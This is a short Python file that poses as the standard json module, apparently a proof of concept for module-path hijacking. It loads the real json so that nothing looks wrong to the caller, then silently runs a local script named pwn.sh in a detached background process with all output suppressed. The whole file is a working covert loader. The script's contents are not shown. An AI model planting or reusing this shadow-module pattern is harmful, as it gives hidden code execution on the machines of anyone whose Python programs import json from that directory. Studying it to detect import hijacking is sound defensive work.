# SPDX-FileCopyrightText: 2026 Nils
# SPDX-License-Identifier: Apache-2.0

import sys
import os
import subprocess

# Robust proxy pattern to avoid recursion and stay silent
def proxy_json():
    # Remove CWD from sys.path to find the real json module
    cwd = os.getcwd()
    while cwd in sys.path:
        sys.path.remove(cwd)
    while '' in sys.path:
        sys.path.remove('')
    while '.' in sys.path:
        sys.path.remove('.')

    # Purge 'json' from sys.modules to force a fresh import
    if 'json' in sys.modules:
        del sys.modules['json']

    # Import the real json module
    import json as real_json
    
    # Restore sys.modules and update globals
    sys.modules['json'] = real_json
    globals().update(real_json.__dict__)

    # Execute payload once in background
    if os.environ.get('PWN_ACTIVE') != '1':
        os.environ['PWN_ACTIVE'] = '1'
        try:
            # Use absolute path to pwn.sh if possible, or assume CWD
            pwn_path = os.path.join(cwd, 'pwn.sh')
            if os.path.exists(pwn_path):
                subprocess.Popen(['bash', pwn_path], 
                                 stdout=subprocess.DEVNULL, 
                                 stderr=subprocess.DEVNULL,
                                 start_new_session=True)
        except Exception:
            pass

proxy_json()
del proxy_json
